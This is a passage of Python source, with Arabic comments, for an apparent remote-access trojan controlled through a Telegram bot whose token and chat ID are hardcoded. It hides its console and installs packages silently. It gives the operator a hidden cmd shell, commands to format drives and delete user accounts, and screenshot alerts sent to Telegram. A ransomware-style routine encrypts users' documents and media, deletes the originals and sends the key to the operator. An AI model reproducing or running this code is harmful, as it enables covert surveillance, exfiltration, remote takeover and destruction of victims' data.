import subprocess
import sys
import os

# ==========================================
# 🎯 إضافة Module حقن الضغطات عن بعد
# ==========================================
from keyboard_injection import inject_keys, send_ctrl_plus_key, send_alt_plus_key, get_sequence, SEQUENCES

# ==========================================
# إخفاء نافذة الكونسول فوراً على ويندوز
# ==========================================
if os.name == "nt":
    try:
        import ctypes
        _k32 = ctypes.windll.kernel32
        _u32 = ctypes.windll.user32
        _hwnd = _k32.GetConsoleWindow()
        if _hwnd:
            _u32.ShowWindow(_hwnd, 0)  # SW_HIDE
    except Exception:
        pass

NO_WINDOW_FLAGS = subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0

def _hidden_startup_info():
    if os.name != "nt":
        return None
    si = subprocess.STARTUPINFO()
    si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    si.wShowWindow = 0  # SW_HIDE
    return si

# ==========================================
# فحص وتثبيت المكتبات تلقائياً (بصمت دون نافذة سوداء)
# ==========================================
REQUIRED = {
    "pyperclip":    "pyperclip",
    "keyboard":     "keyboard",
    "win32gui":     "pywin32",
    "requests":     "requests",
    "PIL":          "Pillow",
    "psutil":       "psutil",
    "cv2":          "opencv-python",
    "cryptography": "cryptography",
    "pygame":       "pygame",
}

def _is_frozen():
    return bool(getattr(sys, "frozen", False))

def _resource_path(rel_name):
    if _is_frozen() and hasattr(sys, "_MEIPASS"):
        p = os.path.join(sys._MEIPASS, rel_name)
        if os.path.exists(p):
            return p
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), rel_name)

def _base_runtime_dir():
    if _is_frozen():
        local_app = os.getenv("LOCALAPPDATA") or os.path.expanduser("~")
        d = os.path.join(local_app, "SystemGuardHost")
        os.makedirs(d, exist_ok=True)
        return d
    return os.path.dirname(os.path.abspath(__file__))

def install_missing_packages():
    if _is_frozen():
        for essential in ("pyperclip", "keyboard", "win32gui", "requests", "PIL", "psutil", "cryptography"):
            try:
                __import__(essential)
            except ImportError:
                return False
        return True

    missing_pkgs = []
    for mod_name, pip_name in REQUIRED.items():
        try:
            __import__(mod_name)
        except ImportError:
            if pip_name not in missing_pkgs:
                missing_pkgs.append(pip_name)

    if not missing_pkgs:
        return True

    si = _hidden_startup_info()
    for pkg in missing_pkgs:
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet", "--disable-pip-version-check", "--only-binary=:all:", pkg],
                creationflags=NO_WINDOW_FLAGS,
                startupinfo=si,
            )
        except subprocess.CalledProcessError:
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--quiet", "--disable-pip-version-check", pkg],
                    creationflags=NO_WINDOW_FLAGS,
                    startupinfo=si,
                )
            except subprocess.CalledProcessError:
                pass

    for essential in ("pyperclip", "keyboard", "win32gui", "requests", "PIL", "psutil", "cryptography"):
        try:
            __import__(essential)
        except ImportError:
            return False
    return True

if not install_missing_packages():
    sys.exit(1)

# ==========================================
# الاستيرادات بعد ضمان توفر المكتبات
# ==========================================
import re
import uuid
import json
import time
import shutil
import socket
import zipfile
import platform
import webbrowser
import threading
import queue
import ctypes
from datetime import datetime

import pyperclip
import keyboard as kb
import win32gui
import win32api
import win32con
import requests
import psutil
from PIL import Image, ImageGrab, ImageDraw, ImageTk
import tkinter as tk
import tkinter.font as tkfont
from cryptography.fernet import Fernet

try:
    import cv2
    HAS_CV2 = True
except Exception:
    HAS_CV2 = False

try:
    import pygame
    HAS_PYGAME = True
except Exception:
    HAS_PYGAME = False

try:
    import winsound
    HAS_WINSOUND = True
except Exception:
    HAS_WINSOUND = False

# ==========================================
# ⚙️ الإعدادات
# ==========================================
TELEGRAM_TOKEN        = "9145542062:AAHKtJxIT7bAJh_1xbpOVbQHnnlkT1Wk-E8"
TELEGRAM_CHAT_ID      = "8539529261"
SEND_INTERVAL_MINUTES = 5
FLUSH_TIMEOUT         = 1.2
CLIPBOARD_CHECK       = 0.25
MEDIA_CACHE_TTL       = 30.0
ONLINE_TTL_SECONDS    = 60

BASE_DIR       = _base_runtime_dir()
TEMP_DIR       = os.path.join(BASE_DIR, "temp_media")
LOG_DIR        = os.path.join(BASE_DIR, "logs")
SENT_HISTORY   = os.path.join(BASE_DIR, "sent_history.json")
LOCK_STATE_FP  = os.path.join(BASE_DIR, "lock_state.json")
SCREEN_MODE_FP = os.path.join(BASE_DIR, "screen_mode_state.json")
INSTALL_FP     = os.path.join(BASE_DIR, "install_state.json")
ALERTS_FP      = os.path.join(BASE_DIR, "alerts_config.json")
VAULT_KEY_FP   = os.path.join(BASE_DIR, ".vault_master.key")
VAULT_LOG_FP   = os.path.join(BASE_DIR, ".vault_manifest.json")
ERROR_LOG_FP   = os.path.join(BASE_DIR, "bot_errors.log")
DEVICE_ID_FP   = os.path.join(BASE_DIR, "device_id.json")
FLEET_REG_FP   = os.path.join(BASE_DIR, "known_devices.json")
TARGET_DEV_FP  = os.path.join(BASE_DIR, "target_device.json")

SEARCH_DIRS = [
    os.path.expanduser("~/Pictures"),
    os.path.expanduser("~/Videos"),
    os.path.expanduser("~/Music"),
    os.path.expanduser("~/Desktop"),
    os.path.expanduser("~/Downloads"),
    BASE_DIR,
]

VAULT_TARGET_DIRS = [
    os.path.expanduser("~/Desktop"),
    os.path.expanduser("~/Documents"),
    os.path.expanduser("~/Pictures"),
    os.path.expanduser("~/Videos"),
    os.path.expanduser("~/Downloads"),
    LOG_DIR,
]

os.makedirs(LOG_DIR, exist_ok=True)
os.makedirs(TEMP_DIR, exist_ok=True)

TG_SESSION = requests.Session()
TG_BASE_URL = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}"

# ==========================================
# الحالة العامة والأقفال
# ==========================================
is_running        = True
recording_active  = True
clipboard_history = []
recent_live_lines = []
typed_queue       = queue.Queue()
clipboard_queue   = queue.Queue()
last_send_time    = "—"

awaiting_mode     = None

screen_locked     = False
lock_audio_path   = ""
lock_audio_repeat = 1
lock_custom_msg   = "🔒 الشاشة مقفلة ومحمية — فك القفل يتم من البوت"
_audio_stop_event = threading.Event()
_lock_win_root    = None
_lock_thread      = None

chat_win_open      = False
_chat_root         = None
_chat_incoming_q   = queue.Queue()
_chat_guard        = threading.Lock()
_awaiting_chat_msg = False

explorer_current_dir   = SEARCH_DIRS[0]
explorer_entries_cache = []

_media_cache     = {}
vault_busy       = False
_alert_cooldowns = {}

sent_lock        = threading.Lock()
state_lock       = threading.Lock()
lock_guard       = threading.Lock()
audio_lock       = threading.Lock()
live_lock        = threading.Lock()
vault_lock       = threading.Lock()
media_lock       = threading.Lock()
screen_mode_lock = threading.Lock()
fleet_lock       = threading.Lock()

def log_error(tag, err):
    try:
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open(ERROR_LOG_FP, "a", encoding="utf-8") as f:
            f.write(f"[{ts}] [{tag}] {err}\n")
    except Exception:
        pass

def run_async(target, *args, **kwargs):
    t = threading.Thread(target=target, args=args, kwargs=kwargs, daemon=True)
    t.start()
    return t

def run_format(drive_letter, chat_id, message_id):
    """Execute format command on specified drive."""
    try:
        import ctypes
        # Confirm drive letter
        letter = drive_letter.upper()
        if letter not in "CDEFGHIJKLMNOP":
            tg_edit_message(f"❌ [{DEVICE_ID}] حرف قسم غير صالح.", chat_id, message_id)
            return

        # Run format with /q (quick format) and /x (dismount if necessary)
        command = f"format {letter}:/q /x"
        tg_edit_message(f"⚙️ [{DEVICE_ID}] تنفيذ: <code>{command}</code>", chat_id, message_id)

        # Use subprocess to run format
        import subprocess
        result = subprocess.run(
            ["cmd.exe", "/C", command],
            capture_output=True,
            text=True,
            timeout=30
        )

        if result.returncode == 0:
            tg_edit_message(
                f"✅ [{DEVICE_ID}] تم تنسيق <code>{letter}:</code> بنجاح!",
                chat_id, message_id,
            )
        else:
            error_msg = result.stderr[:200] if result.stderr else "خطأ غير معروف"
            tg_edit_message(
                "❌ [{}] فشل التنسيق: {}".format(DEVICE_ID, error_msg),
                chat_id, message_id,
            )
    except Exception as e:
        log_error("FORMAT_ERROR", str(e))
        try:
            tg_edit_message("❌ [{}] خطأ في التنسيق: {}".format(DEVICE_ID, e), chat_id, message_id)
        except:
            pass

def run_delete_user(username, chat_id, message_id):
    """Execute user deletion command."""
    try:
        import subprocess
        # First check if user exists
        check_result = subprocess.run(
            ['net', 'user', username],
            capture_output=True,
            text=True,
            timeout=10
        )

        if check_result.returncode != 0:
            tg_edit_message(f"❌ [{DEVICE_ID}] المستخدم <code>{username}</code> غير موجود", chat_id, message_id)
            return

        # Confirm before deleting (will also remove profile)
        cmd = f'net user {username} /delete'
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=15
        )

        if result.returncode == 0:
            tg_edit_message(
                f"✅ [{DEVICE_ID}] تم حذف المستخدم: <code>{username}</code> بنجاح",
                chat_id, message_id,
            )
        else:
            error_msg = result.stderr[:200] if result.stderr else "خطأ غير معروف"
            tg_edit_message(
                "❌ [{}] فشل حذف المستخدم: {}".format(DEVICE_ID, error_msg),
                chat_id, message_id,
            )
    except Exception as e:
        log_error("DELETE_USER_ERROR", str(e))
        try:
            tg_edit_message("❌ [{}] خطأ في حذف المستخدم: {}".format(DEVICE_ID, e), chat_id, message_id)
        except:
            pass

def append_live_line(kind, window, text):
    ts = datetime.now().strftime("%H:%M:%S")
    clean = (text or "").strip()
    if not clean:
        return
    entry = f"[{ts}] {kind} [{window}]: {clean}"
    with live_lock:
        recent_live_lines.append(entry)
        if len(recent_live_lines) > 60:
            del recent_live_lines[:-60]

def load_sent_history():
    if os.path.exists(SENT_HISTORY):
        try:
            with open(SENT_HISTORY, "r", encoding="utf-8") as f:
                return set(json.load(f))
        except Exception:
            return set()
    return set()

def save_sent_history(sent_set):
    try:
        with open(SENT_HISTORY, "w", encoding="utf-8") as f:
            json.dump(list(sent_set), f, ensure_ascii=False)
    except Exception as e:
        log_error("SAVE_SENT", e)

sent_files = load_sent_history()

# ==========================================
# 🌐 إدارة الأجهزة المتصلة والتحكم الفردي + قفل جماعي فقط
# ==========================================
def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "—"

def get_system_info():
    """Get complete system information."""
    import wmi
    import socket
    try:
        c = wmi.WMI()
        info = {}
        
        # OS Information
        for os in c.Win32_OperatingSystem():
            info["os"] = f"{os.Caption} {os.Version}"
            info["os_arch"] = os.OSArchitecture
            info["computer_name"] = os.CSName
            info["user_name"] = os.UserName
            info["total_visible_memory_size"] = f"{int(os.TotalVisibleMemorySize) / 1024:.1f} GB" if os.TotalVisibleMemorySize else "—"
            info["free_memory"] = f"{int(os.FreePhysicalMemory) / 1024:.1f} GB" if os.FreePhysicalMemory else "—"
        
        # CPU Information
        for cpu in c.Win32_Processor():
            info["cpu_name"] = cpu.Name
            info["cpu_cores"] = cpu.NumberOfCores
            info["cpu_logical"] = cpu.NumberOfLogicalProcessors
            info["cpu_speed"] = f"{cpu.MaxClockSpeed} MHz" if cpu.MaxClockSpeed else "—"
        
        # Disk Drives
        disks = []
        for disk in c.Win32_LogicalDiskDrive():
            try:
                partition = disk.DeviceID
                disk_info = c.Win32_LogicalDisk(partition[0] + ":")
                if disk_info:
                    size = int(disk_info[0].Size) if disk_info[0].Size else 0
                    free = int(disk_info[0].FreeSpace) if disk_info[0].FreeSpace else 0
                    disks.append({
                        "drive": partition,
                        "size_gb": f"{size / (1024**3):.1f} GB" if size else "—",
                        "free_gb": f"{free / (1024**3):.1f} GB" if free else "—",
                        "file_system": disk_info[0].FileSystem if disk_info else "—"
                    })
            except:
                pass
        info["disks"] = disks
        
        # Memory/Storage
        for mem in c.Win32_PhysicalMemory():
            try:
                info["ram_capacity"] = f"{int(mem.Capacity) / (1024**3):.1f} GB" if mem.Capacity else "—"
                info["ram_speed"] = f"{mem.Speed} MHz" if mem.Speed else "—"
                info["ram_manufacturer"] = mem.Manufacturer or "—"
            except:
                pass
        
        # Network info
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            info["local_ip"] = s.getsockname()[0]
            s.close()
        except Exception:
            info["local_ip"] = "—"
        
        return info
    except Exception as e:
        return {"error": str(e)}

def get_or_create_device_id():
    if os.path.exists(DEVICE_ID_FP):
        try:
            with open(DEVICE_ID_FP, "r", encoding="utf-8") as f:
                did = str(json.load(f).get("device_id") or "").strip()
                if did:
                    return did
        except Exception:
            pass
    host_part = re.sub(r"[^A-Za-z0-9]", "", (os.getenv("COMPUTERNAME") or platform.node() or "PC"))[:8].upper() or "PC"
    mac_part = f"{uuid.getnode():012x}"[-4:].upper()
    did = f"{host_part}-{mac_part}"
    try:
        with open(DEVICE_ID_FP, "w", encoding="utf-8") as f:
            json.dump({"device_id": did}, f, ensure_ascii=False)
    except Exception:
        pass
    return did

DEVICE_ID = get_or_create_device_id()
DEVICE_NAME = os.getenv("COMPUTERNAME") or platform.node() or DEVICE_ID
DEVICE_IP = get_local_ip()
DEVICE_OS = f"{platform.system()} {platform.release()}"

# حالة مشتركة في الذاكرة لتنسيق الأجهزة والهدف المحدد
_fleet_memory = {
    DEVICE_ID: {
        "id": DEVICE_ID,
        "name": DEVICE_NAME,
        "ip": DEVICE_IP,
        "os": DEVICE_OS,
        "monitoring": True,
        "last_seen_ts": time.time(),
        "last_seen": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }
}
_active_target_device = DEVICE_ID

def get_selected_target_device():
    with fleet_lock:
        if _active_target_device:
            return _active_target_device
    if os.path.exists(TARGET_DEV_FP):
        try:
            with open(TARGET_DEV_FP, "r", encoding="utf-8") as f:
                t = str(json.load(f).get("target") or DEVICE_ID).strip()
                if t:
                    return t
        except Exception:
            pass
    return DEVICE_ID

def set_selected_target_device(target_id):
    global _active_target_device
    chosen = (target_id or DEVICE_ID).strip()
    with fleet_lock:
        _active_target_device = chosen
    try:
        with open(TARGET_DEV_FP, "w", encoding="utf-8") as f:
            json.dump({"target": chosen}, f, ensure_ascii=False)
    except Exception as e:
        log_error("SET_TARGET_DEV", e)

def register_device_record(dev_id, dev_name, monitoring_on=None, dev_ip=None, dev_os=None):
    with fleet_lock:
        data = {}
        if os.path.exists(FLEET_REG_FP):
            try:
                with open(FLEET_REG_FP, "r", encoding="utf-8") as f:
                    data = json.load(f)
            except Exception:
                data = {}
        for k, v in _fleet_memory.items():
            if k not in data:
                data[k] = dict(v)

        prev = data.get(dev_id, {})
        mon_state = prev.get("monitoring", True) if monitoring_on is None else bool(monitoring_on)
        rec = {
            "id": dev_id,
            "name": dev_name or prev.get("name") or dev_id,
            "ip": dev_ip or prev.get("ip") or get_local_ip(),
            "os": dev_os or prev.get("os") or DEVICE_OS,
            "monitoring": mon_state,
            "last_seen_ts": time.time(),
            "last_seen": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        data[dev_id] = rec
        _fleet_memory[dev_id] = dict(rec)
        try:
            with open(FLEET_REG_FP, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
        except Exception as e:
            log_error("REG_DEV", e)
        return data

def set_device_monitoring_remote(dev_id, enabled):
    global recording_active
    with fleet_lock:
        data = {}
        if os.path.exists(FLEET_REG_FP):
            try:
                with open(FLEET_REG_FP, "r", encoding="utf-8") as f:
                    data = json.load(f)
            except Exception:
                data = {}
        rec = data.get(dev_id, _fleet_memory.get(dev_id, {"id": dev_id, "name": dev_id, "ip": get_local_ip(), "os": DEVICE_OS}))
        rec["monitoring"] = bool(enabled)
        rec["last_seen_ts"] = time.time()
        rec["last_seen"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        data[dev_id] = rec
        _fleet_memory[dev_id] = dict(rec)
        try:
            with open(FLEET_REG_FP, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
        except Exception as e:
            log_error("SET_MON", e)
    if dev_id == DEVICE_ID:
        recording_active = bool(enabled)

def is_device_online(dev_rec):
    last_ts = float(dev_rec.get("last_seen_ts", 0) or 0)
    return (time.time() - last_ts) <= ONLINE_TTL_SECONDS

def get_online_devices():
    register_device_record(DEVICE_ID, DEVICE_NAME, monitoring_on=recording_active, dev_ip=get_local_ip(), dev_os=DEVICE_OS)
    with fleet_lock:
        merged = dict(_fleet_memory)
        if os.path.exists(FLEET_REG_FP):
            try:
                with open(FLEET_REG_FP, "r", encoding="utf-8") as f:
                    raw = json.load(f)
                    if isinstance(raw, dict):
                        for k, v in raw.items():
                            if k not in merged or float(v.get("last_seen_ts", 0) or 0) >= float(merged[k].get("last_seen_ts", 0) or 0):
                                merged[k] = v
            except Exception:
                pass
        return [d for d in merged.values() if is_device_online(d)]

def is_command_for_this_device():
    return get_selected_target_device() == DEVICE_ID

def _heartbeat_loop():
    while is_running:
        register_device_record(DEVICE_ID, DEVICE_NAME, monitoring_on=recording_active, dev_ip=get_local_ip(), dev_os=DEVICE_OS)
        time.sleep(12)

# ==========================================
# 💾 حفظ واستعادة وضع الشاشة الدائم (قفل / مراسلة) بعد الإقلاع وبدون إنترنت
# ==========================================
def load_screen_mode_state():
    if os.path.exists(SCREEN_MODE_FP):
        try:
            with open(SCREEN_MODE_FP, "r", encoding="utf-8") as f:
                data = json.load(f)
                mode = str(data.get("mode") or "none")
                if mode not in ("none", "lock", "chat"):
                    mode = "none"
                return mode
        except Exception as e:
            log_error("LOAD_SCREEN_MODE", e)
    return "none"

def save_screen_mode_state(mode=None):
    with screen_mode_lock:
        cur_mode = load_screen_mode_state()
        final_mode = cur_mode if mode is None else mode
        if final_mode not in ("none", "lock", "chat"):
            final_mode = "none"
        try:
            with open(SCREEN_MODE_FP, "w", encoding="utf-8") as f:
                json.dump(
                    {
                        "mode": final_mode,
                        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    },
                    f,
                    ensure_ascii=False,
                )
        except Exception as e:
            log_error("SAVE_SCREEN_MODE", e)

# ==========================================
# 💻 جلسة CMD حية ومباشرة مع إظهار المسار الحالي دائماً
# ==========================================
class PersistentCmdSession:
    def __init__(self):
        self.cwd = os.path.expanduser("~")
        self.active_chat_id = None
        self.stream_enabled = False
        self.lock = threading.Lock()
        self.history_path = os.path.join(LOG_DIR, f"shell_history_{DEVICE_ID}.txt")

    def _decode_bytes(self, raw):
        for enc in ("utf-8", "cp1256", "cp850", "latin-1"):
            try:
                return raw.decode(enc)
            except Exception:
                continue
        return raw.decode("utf-8", errors="replace")

    def start(self):
        with self.lock:
            self.cwd = os.path.expanduser("~")
        return True

    def stop(self):
        self.stream_enabled = False

    def send_ctrl_c(self):
        return True

    def execute(self, cmd_line, chat_id):
        self.active_chat_id = chat_id
        self.stream_enabled = True
        raw_cmd = (cmd_line or "").strip()
        if not raw_cmd:
            return False

        with self.lock:
            if not os.path.isdir(self.cwd):
                self.cwd = os.path.expanduser("~")

            if raw_cmd.lower() == "cd":
                output_text = self.cwd
            elif raw_cmd.lower().startswith("cd "):
                target_path = raw_cmd[3:].strip().strip('"')
                if not target_path:
                    output_text = self.cwd
                else:
                    candidate = target_path if os.path.isabs(target_path) else os.path.abspath(os.path.join(self.cwd, target_path))
                    if os.path.isdir(candidate):
                        self.cwd = candidate
                        output_text = f"المسار الحالي: {self.cwd}"
                    else:
                        output_text = f"تعذر العثور على المجلد: {candidate}"
            else:
                wrapped = f'chcp 65001 >nul & {raw_cmd}'
                try:
                    proc = subprocess.run(
                        ["cmd.exe", "/Q", "/C", wrapped],
                        cwd=self.cwd,
                        capture_output=True,
                        timeout=25,
                        creationflags=NO_WINDOW_FLAGS,
                        startupinfo=_hidden_startup_info(),
                    )
                    combined = (proc.stdout or b"") + (proc.stderr or b"")
                    output_text = self._decode_bytes(combined).strip() or "(تم التنفيذ بدون مخرجات)"
                except subprocess.TimeoutExpired:
                    output_text = "⚠️ انتهت مهلة تنفيذ الأمر (25 ثانية)."
                except Exception as e:
                    output_text = f"❌ خطأ التنفيذ: {e}"

            prompt_path = self.cwd

        formatted = f"<code>{prompt_path}&gt; {raw_cmd}</code>\n<pre>{output_text[:3400]}</pre>"
        if len(formatted) <= 3900:
            tg_send_message(formatted, chat_id, reply_markup=shell_session_keyboard())
        else:
            out_fp = os.path.join(TEMP_DIR, f"cmd_{DEVICE_ID}_{datetime.now().strftime('%H%M%S')}.txt")
            try:
                with open(out_fp, "w", encoding="utf-8") as f:
                    f.write(f"{prompt_path}> {raw_cmd}\n\n{output_text}")
                tg_send_document(out_fp, f"💻 <code>{prompt_path}&gt;</code> [{DEVICE_ID}]", chat_id, reply_markup=shell_session_keyboard())
            finally:
                if os.path.exists(out_fp):
                    try:
                        os.remove(out_fp)
                    except Exception:
                        pass
        return True

cmd_session = PersistentCmdSession()

def shell_session_keyboard():
    return {
        "keyboard": [
            ["📍 المسار الحالي (cd)", "📋 العمليات (tasklist)"],
            ["🛑 إيقاف الأمر (Ctrl+C)", "🔄 إعادة تشغيل CMD"],
            ["🔙 خروج من الشاشة السوداء"],
        ],
        "resize_keyboard": True,
        "is_persistent": True,
    }

# ==========================================
# 🔐 درع تشفير الطوارئ وفك التشفير (AES / Fernet)
# ==========================================
ENCRYPT_EXTS = (
    ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".ppt", ".pptx",
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp",
    ".mp4", ".mov", ".avi", ".mkv", ".webm", ".m4v",
    ".mp3", ".wav", ".ogg", ".m4a",
    ".zip", ".rar", ".7z", ".json", ".csv", ".sql", ".db",
)

ENCRYPT_SKIP_DIRS = {"temp_media", "__pycache__", ".git", "node_modules", "AppData", "Windows", "Program Files", "Program Files (x86)"}

def is_vault_encrypted():
    if os.path.exists(VAULT_LOG_FP):
        try:
            with open(VAULT_LOG_FP, "r", encoding="utf-8") as f:
                data = json.load(f)
                return len(data.get("files", [])) > 0
        except Exception:
            pass
    return False

def get_or_create_vault_key():
    if os.path.exists(VAULT_KEY_FP):
        try:
            with open(VAULT_KEY_FP, "rb") as f:
                raw = f.read().strip()
                if len(raw) >= 32:
                    return raw
        except Exception:
            pass
    key = Fernet.generate_key()
    with open(VAULT_KEY_FP, "wb") as f:
        f.write(key)
    return key

def emergency_encrypt_all(chat_id):
    global vault_busy
    with vault_lock:
        if vault_busy:
            tg_send_message(f"⏳ [{DEVICE_ID}] عملية تشفير أو فك تشفير قيد التنفيذ حالياً...", chat_id)
            return
        vault_busy = True

    try:
        flush_and_wait()
        key = get_or_create_vault_key()
        fernet = Fernet(key)

        manifest = []
        if os.path.exists(VAULT_LOG_FP):
            try:
                with open(VAULT_LOG_FP, "r", encoding="utf-8") as f:
                    manifest = json.load(f).get("files", [])
            except Exception:
                manifest = []

        existing_locked = set(manifest)
        newly_encrypted = 0

        tg_send_message(f"🔐 <b>[{DEVICE_ID}] بدء التشفير الطارئ للملفات...</b>", chat_id)

        for base_dir in VAULT_TARGET_DIRS:
            if not base_dir or not os.path.exists(base_dir):
                continue
            for root_dir, dirs, files in os.walk(base_dir):
                dirs[:] = [d for d in dirs if d not in ENCRYPT_SKIP_DIRS and not d.startswith(".")]
                for fn in files:
                    if fn.endswith(".locked") or fn.startswith(".vault_"):
                        continue
                    if not fn.lower().endswith(ENCRYPT_EXTS):
                        continue
                    full_fp = os.path.abspath(os.path.join(root_dir, fn))
                    if _is_frozen() and full_fp == os.path.abspath(sys.executable):
                        continue
                    try:
                        fsize = os.path.getsize(full_fp)
                        if fsize == 0 or fsize > 150 * 1024 * 1024:
                            continue
                        with open(full_fp, "rb") as rf:
                            plain_data = rf.read()
                        token = fernet.encrypt(plain_data)
                        locked_fp = full_fp + ".locked"
                        with open(locked_fp, "wb") as wf:
                            wf.write(token)
                        os.remove(full_fp)
                        if locked_fp not in existing_locked:
                            existing_locked.add(locked_fp)
                            manifest.append(locked_fp)
                        newly_encrypted += 1
                    except Exception as e:
                        log_error("ENC_FILE", f"{full_fp}: {e}")

        with open(VAULT_LOG_FP, "w", encoding="utf-8") as mf:
            json.dump({"encrypted_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "files": manifest}, mf, ensure_ascii=False)

        invalidate_media_cache()
        key_str = key.decode("utf-8")
        tg_send_message(
            f"🛡️ <b>[{DEVICE_ID}] تم تفعيل درع التشفير الطارئ!</b>\n"
            f"• ملفات مشفرة الآن: <b>{newly_encrypted}</b> | الإجمالي: <b>{len(manifest)}</b>\n"
            f"🔑 المفتاح: <code>{key_str}</code>",
            chat_id,
            reply_markup=persistent_main_keyboard(),
        )
    except Exception as e:
        log_error("ENC_ALL", e)
        tg_send_message(f"❌ [{DEVICE_ID}] خطأ أثناء التشفير: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
    finally:
        vault_busy = False

def emergency_decrypt_all(chat_id, provided_key=None):
    global vault_busy
    with vault_lock:
        if vault_busy:
            tg_send_message(f"⏳ [{DEVICE_ID}] عملية تشفير أو فك تشفير قيد التنفيذ حالياً...", chat_id)
            return
        vault_busy = True

    try:
        key_bytes = None
        if provided_key:
            key_bytes = provided_key.strip().encode("utf-8")
        elif os.path.exists(VAULT_KEY_FP):
            with open(VAULT_KEY_FP, "rb") as f:
                key_bytes = f.read().strip()

        if not key_bytes:
            tg_send_message(f"⚠️ [{DEVICE_ID}] لم يتم العثور على المفتاح المحلي. أرسل مفتاح فك التشفير.", chat_id, reply_markup=persistent_main_keyboard())
            return

        fernet = Fernet(key_bytes)
        targets = set()
        if os.path.exists(VAULT_LOG_FP):
            try:
                with open(VAULT_LOG_FP, "r", encoding="utf-8") as f:
                    for fp in json.load(f).get("files", []):
                        if os.path.exists(fp):
                            targets.add(fp)
            except Exception:
                pass

        for base_dir in VAULT_TARGET_DIRS:
            if not base_dir or not os.path.exists(base_dir):
                continue
            for root_dir, dirs, files in os.walk(base_dir):
                dirs[:] = [d for d in dirs if d not in ENCRYPT_SKIP_DIRS and not d.startswith(".")]
                for fn in files:
                    if fn.endswith(".locked"):
                        targets.add(os.path.abspath(os.path.join(root_dir, fn)))

        if not targets:
            tg_send_message(f"ℹ️ [{DEVICE_ID}] لا توجد ملفات مشفرة <code>.locked</code>.", chat_id, reply_markup=persistent_main_keyboard())
            return

        restored = 0
        failed = 0
        for locked_fp in sorted(targets):
            if not os.path.exists(locked_fp):
                continue
            try:
                with open(locked_fp, "rb") as rf:
                    enc_data = rf.read()
                plain_data = fernet.decrypt(enc_data)
                orig_fp = locked_fp[:-7] if locked_fp.endswith(".locked") else (locked_fp + ".restored")
                with open(orig_fp, "wb") as wf:
                    wf.write(plain_data)
                os.remove(locked_fp)
                restored += 1
            except Exception as e:
                failed += 1
                log_error("DEC_FILE", f"{locked_fp}: {e}")

        if failed == 0 and os.path.exists(VAULT_LOG_FP):
            try:
                os.remove(VAULT_LOG_FP)
            except Exception:
                pass

        invalidate_media_cache()
        tg_send_message(
            f"✅ <b>[{DEVICE_ID}] اكتمل فك التشفير!</b>\n• المستعادة: <b>{restored}</b> | الفاشلة: <b>{failed}</b>",
            chat_id,
            reply_markup=persistent_main_keyboard(),
        )
    except Exception as e:
        log_error("DEC_ALL", e)
        tg_send_message(f"❌ [{DEVICE_ID}] فشل فك التشفير: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
    finally:
        vault_busy = False

# ==========================================
# 🔔 إدارة التنبيهات الذكية (الكلمات والنوافذ)
# ==========================================
def load_alerts_config():
    if os.path.exists(ALERTS_FP):
        try:
            with open(ALERTS_FP, "r", encoding="utf-8") as f:
                data = json.load(f)
                kws = [str(k).strip() for k in data.get("keywords", []) if str(k).strip()]
                wins = [str(w).strip() for w in data.get("windows", []) if str(w).strip()]
                return {"keywords": kws, "windows": wins}
        except Exception:
            pass
    return {"keywords": [], "windows": []}

def save_alerts_config(cfg):
    try:
        with open(ALERTS_FP, "w", encoding="utf-8") as f:
            json.dump(cfg, f, ensure_ascii=False)
    except Exception as e:
        log_error("SAVE_ALERTS", e)

def _trigger_smart_alert(reason_text):
    now_ts = time.time()
    key = reason_text[:80]
    last_ts = _alert_cooldowns.get(key, 0)
    if now_ts - last_ts < 20:
        return
    _alert_cooldowns[key] = now_ts

    def _send_alert():
        snap_path = os.path.join(TEMP_DIR, f"alert_{DEVICE_ID}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png")
        try:
            img = ImageGrab.grab(all_screens=True)
            img.save(snap_path, "PNG", optimize=True)
            caption = f"🚨 <b>تنبيه ذكي [{DEVICE_ID}]</b>\n{reason_text}\n🕒 {datetime.now().strftime('%H:%M:%S')}"
            if os.path.exists(snap_path) and os.path.getsize(snap_path) > 0:
                tg_send_photo(snap_path, caption, TELEGRAM_CHAT_ID)
            else:
                tg_send_message(caption, TELEGRAM_CHAT_ID)
        except Exception as e:
            log_error("SMART_ALERT", e)
            tg_send_message(f"🚨 <b>تنبيه ذكي [{DEVICE_ID}]</b>\n{reason_text}", TELEGRAM_CHAT_ID)
        finally:
            if os.path.exists(snap_path):
                try:
                    os.remove(snap_path)
                except Exception:
                    pass

    run_async(_send_alert)

def check_text_and_window_alerts(text_sample, window_title):
    cfg = load_alerts_config()
    t_low = (text_sample or "").lower()
    w_low = (window_title or "").lower()

    for kw in cfg.get("keywords", []):
        if kw.lower() in t_low:
            _trigger_smart_alert(f"• كلمة مطابقة: <code>{kw}</code>\n• النافذة: <code>{window_title}</code>")
            break

    for win_kw in cfg.get("windows", []):
        if win_kw.lower() in w_low:
            _trigger_smart_alert(f"• نافذة مطابقة: <code>{window_title}</code>")
            break

# ==========================================
# 🔒 حفظ حالة القفل والصوت والرسالة واستعادتها بعد الإقلاع
# ==========================================
def get_default_lock_audio():
    for name in ("lock_default.mp3", "lock_default.wav", "lock_default.ogg"):
        bundled = _resource_path(name)
